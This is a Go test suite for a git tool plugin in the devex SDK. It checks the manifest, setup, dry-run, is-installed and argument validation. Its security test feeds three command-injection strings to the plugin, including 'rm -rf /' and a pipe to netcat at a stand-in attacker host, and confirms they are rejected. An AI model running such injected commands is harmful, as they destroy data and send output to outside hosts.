package main_test

import (
	"context"
	"path/filepath"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	main "github.com/jameswlane/devex/packages/tool-git"
)

var _ = Describe("Git Tool", func() {
	var plugin *main.GitPlugin

	BeforeEach(func() {
		plugin = main.NewGitPlugin()
	})

	Describe("Manifest and Protocol v2", func() {
		It("exposes protocol v2 manifest fields", func() {
			info := plugin.Info()
			Expect(info.APIVersion).To(Equal(sdk.APIVersion))
			Expect(info.Name).To(Equal("tool-git"))
			Expect(info.Provides).To(Equal([]string{"git"}))
			Expect(info.Roles).To(Equal([]string{"vcs"}))
			Expect(info.SupportsDescribe).To(BeTrue())
		})

		It("refuses requests with a mismatched api_version", func() {
			req := sdktest.NewRequest("status").
				APIVersion(sdk.APIVersion + 1).
				Build()
			_, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("API version"))
		})

		It("returns a schema response for the built-in schema command", func() {
			resp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandSchema).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).NotTo(BeEmpty())
		})

		It("describes setup and config without executing git", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "git")

			desc, err := sdktest.DescribeProvider(context.Background(), plugin, sdktest.NewRequest("setup").
				Settings(main.GitSettings{
					Name:     "Ada Lovelace",
					Email:    "ada@example.com",
					Defaults: true,
				}).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(desc.Validate()).To(Succeed())
			Expect(desc.Actions).To(HaveLen(3))
			Expect(recorder.Calls("git")).To(BeEmpty())
		})

		It("emits structured progress and result data for setup", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "git")
			req := sdktest.NewRequest("setup").
				Settings(map[string]any{
					"name": "Ada Lovelace", "email": "ada@example.com",
				}).Build()

			resp, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Progress).NotTo(BeEmpty())
			Expect(resp.Results).To(HaveLen(1))
			Expect(resp.Results[0].Item).To(Equal("git"))
			Expect(resp.Results[0].Status).To(Equal(sdk.StatusInstalled))
			Expect(resp.Results[0].Changes).To(HaveLen(2))

			Expect(resp.Results[0].Data).To(MatchJSON(`{"changes":[],"undo":[]}`))
			Expect(recorder.Calls("git")).To(Equal([]sdktest.Call{
				{Args: []string{"config", "--global", "user.name", "Ada Lovelace"}},
				{Args: []string{"config", "--global", "user.email", "ada@example.com"}},
			}))
		})

		It("supports dry_run for setup without running git", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "git")
			req := sdktest.NewRequest("setup").
				Settings(main.GitSettings{Name: "Ada", Email: "ada@example.com"}).
				DryRun(true).
				Build()
			resp, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(HaveLen(1))
			Expect(resp.Results[0].Status).To(Equal(sdk.StatusPlanned))
			Expect(recorder.Calls("git")).To(BeEmpty())
		})

		It("fails is-installed when Git is there but can't run", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "git")
			recorder.Script("git", []string{"--version"}, sdktest.Response{ExitCode: 127, Stderr: "libpcre2-8.so.0: cannot open shared object file\n"})

			resp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandIsInstalled).Build())
			message := "git is installed but can't run: exit status 127: libpcre2-8.so.0: cannot open shared object file"
			Expect(err).To(MatchError(ContainSubstring(message)))
			Expect(resp.Results).To(HaveLen(1))
			Expect(resp.Results[0].Status).To(Equal(sdk.StatusFailed))
			Expect(resp.Results[0].Error).To(Equal(message))
			// Callers install what is missing.
			Expect(resp.MissingItems()).To(BeEmpty())
		})
		It("reports git installation status via is-installed", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "git")
			recorder.Script("git", []string{"--version"}, sdktest.Response{Stdout: "git version 2.43.0\n"})

			resp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandIsInstalled).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(HaveLen(1))
			Expect(resp.Results[0].Status).To(Equal(sdk.StatusInstalled))
			Expect(resp.Results[0].Version).To(Equal("git version 2.43.0"))
		})

	})

	Describe("Execute", func() {
		Context("with invalid commands", func() {
			It("should return error for unknown command", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("invalid-command").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("unknown command"))
			})
		})
	})

	Describe("Security", func() {
		Context("command validation", func() {
			It("should reject commands with dangerous characters", func() {
				dangerousCommands := []string{
					"config; rm -rf /",
					"aliases && curl malicious.com",
					"status | nc attacker.com 4444",
				}

				for _, cmd := range dangerousCommands {
					_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(cmd).Build())
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(ContainSubstring("potentially dangerous character"))
				}
			})
		})
	})

	Describe("Command arguments", func() {
		var (
			recorder  *sdktest.Recorder
			gitConfig string
			keyPath   string
		)

		BeforeEach(func() {
			home := GinkgoT().TempDir()
			GinkgoT().Setenv("HOME", home)
			GinkgoT().Setenv("USERPROFILE", home)
			gitConfig = filepath.Join(home, ".gitconfig")
			GinkgoT().Setenv("GIT_CONFIG_GLOBAL", gitConfig)
			keyPath = filepath.Join(home, "id_devex")
			recorder = sdktest.NewRecorder(GinkgoT(), "git", "ssh-keygen")
		})

		noCallsOrWrites := func() {
			Expect(recorder.Calls("git")).To(BeEmpty())
			Expect(recorder.Calls("ssh-keygen")).To(BeEmpty())
			Expect(gitConfig).NotTo(BeAnExistingFile())
			Expect(keyPath).NotTo(BeAnExistingFile())
		}

		DescribeTable("refuses arguments on commands that take none",
			func(command string, want string) {
				for _, dryRun := range []bool{false, true} {
					req := sdktest.NewRequest(command).DryRun(dryRun).Item(main.GitItem{ID: "extra"}).Build()
					_, err := sdktest.RunProvider(context.Background(), plugin, req)
					Expect(err).To(MatchError(ContainSubstring(want)))
				}
				noCallsOrWrites()
			},
			Entry("excludes-file", "excludes-file", "excludes-file takes no arguments"),
			Entry("status", "status", "status takes no arguments"),
			Entry("ssh", "ssh", "ssh takes no arguments"),
		)

		It("refuses arguments in describe ssh without running native commands", func() {
			req := sdktest.NewRequest("ssh").
				Settings(main.GitSettings{Mode: "generate", Path: keyPath}).
				Item(main.GitItem{ID: "extra"}).
				Build()
			_, err := sdktest.DescribeProvider(context.Background(), plugin, req)
			Expect(err).To(MatchError(ContainSubstring("ssh takes no arguments")))
			noCallsOrWrites()
		})

		DescribeTable("refuses extra or ignored items for config and setup including dry-run and describe",
			func(command string) {
				cases := []struct {
					settings main.GitSettings
					items    []main.GitItem
					want     string
				}{
					{
						items: []main.GitItem{{ID: "extra", Packages: []string{"extra"}}},
						want:  command + " takes no positional arguments",
					},
					{
						items: []main.GitItem{{ID: "git", Packages: []string{"git"}}},
						want:  command + " takes no positional arguments",
					},
					{
						items: []main.GitItem{{Name: "Ada"}, {Name: "Grace"}},
						want:  command + " takes at most one item",
					},
					{
						items: []main.GitItem{{ID: "other", Name: "Ada"}},
						want:  command + " takes no positional arguments",
					},
					{
						settings: main.GitSettings{Name: "Grace"},
						items:    []main.GitItem{{Name: "Ada"}},
						want:     "conflicting name",
					},
				}
				for _, tc := range cases {
					for _, dryRun := range []bool{false, true} {
						b := sdktest.NewRequest(command).DryRun(dryRun).Settings(tc.settings)
						for _, item := range tc.items {
							b = b.Item(item)
						}
						_, err := sdktest.RunProvider(context.Background(), plugin, b.Build())
						Expect(err).To(MatchError(ContainSubstring(tc.want)))
					}
					b := sdktest.NewRequest(command).Settings(tc.settings)
					for _, item := range tc.items {
						b = b.Item(item)
					}
					_, err := sdktest.DescribeProvider(context.Background(), plugin, b.Build())
					Expect(err).To(MatchError(ContainSubstring(tc.want)))
				}
				noCallsOrWrites()
			},
			Entry("config", "config"),
			Entry("setup", "setup"),
		)

		It("accepts a single item carrying name and email for config and setup", func() {
			for _, command := range []string{"config", "setup"} {
				req := sdktest.NewRequest(command).
					DryRun(true).
					Item(main.GitItem{Name: "Ada Lovelace", Email: "ada@example.com"}).
					Build()
				resp, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).NotTo(HaveOccurred())
				Expect(resp.Results).To(HaveLen(1))
				Expect(resp.Results[0].Status).To(Equal(sdk.StatusPlanned))
			}
			noCallsOrWrites()
		})

		It("accepts git and refuses other names on is-installed", func() {
			recorder.Script("git", []string{"--version"}, sdktest.Response{Stdout: "git version 2.43.0\n"})
			req, err := sdk.RequestFromArgs(sdk.CommandIsInstalled, []string{"git"})
			Expect(err).NotTo(HaveOccurred())
			resp, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).NotTo(HaveOccurred())
			res, ok := resp.ResultFor("git")
			Expect(ok).To(BeTrue(), "%+v", resp.Results)
			Expect(res.Status).To(Equal(sdk.StatusInstalled))

			recorder.Reset()
			for _, bad := range [][]main.GitItem{
				{{ID: "curl", Packages: []string{"curl"}}},
				{{ID: "git"}, {ID: "curl"}},
			} {
				for _, dryRun := range []bool{false, true} {
					b := sdktest.NewRequest(sdk.CommandIsInstalled).DryRun(dryRun)
					for _, item := range bad {
						b = b.Item(item)
					}
					_, err := sdktest.RunProvider(context.Background(), plugin, b.Build())
					Expect(err).To(MatchError(ContainSubstring("is-installed only checks git")))
				}
			}
			noCallsOrWrites()
		})
	})
})
